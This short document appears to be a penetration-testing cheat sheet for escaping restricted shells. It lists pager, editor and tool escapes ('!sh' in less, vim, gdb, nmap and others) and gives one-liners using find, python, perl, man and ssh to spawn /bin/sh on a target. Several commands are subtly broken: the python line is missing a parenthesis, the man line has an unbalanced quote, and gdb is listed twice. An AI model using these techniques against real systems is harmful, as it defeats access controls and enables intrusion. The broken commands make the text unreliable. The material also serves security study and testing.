You can use the following binaries to escape a shell. 
You will need to type in the characters as listed in the command highlighting otherwise the escape won't work properly:

+ less: `!sh`
+ more: `!sh`
+ vim/vi: `!sh`
+ nmap --interactive: `!sh`
+ ftp: `!sh`
+ gdb: `!sh`
+ gdb: `!sh`
+ man: `!sh` 

You can also exploit man using the bash CLI:
``` bash
man -P "id" man"
```
You can also use the find command to escape the shell:

``` bash
# Note requires the test file to exist for us to execute
find /home/bob -name test -exec /bin/sh \;
```

Escape using python:
``` bash
python -c 'import pty; pty.spawn("/bin/sh"'
```
Escape using perl:
``` bash
perl -e 'exec "/bin/sh";'
```
Escape using ssh (if we have creds):
``` bash
ssh restricted_user@targetserver -t "/bin/sh"
```
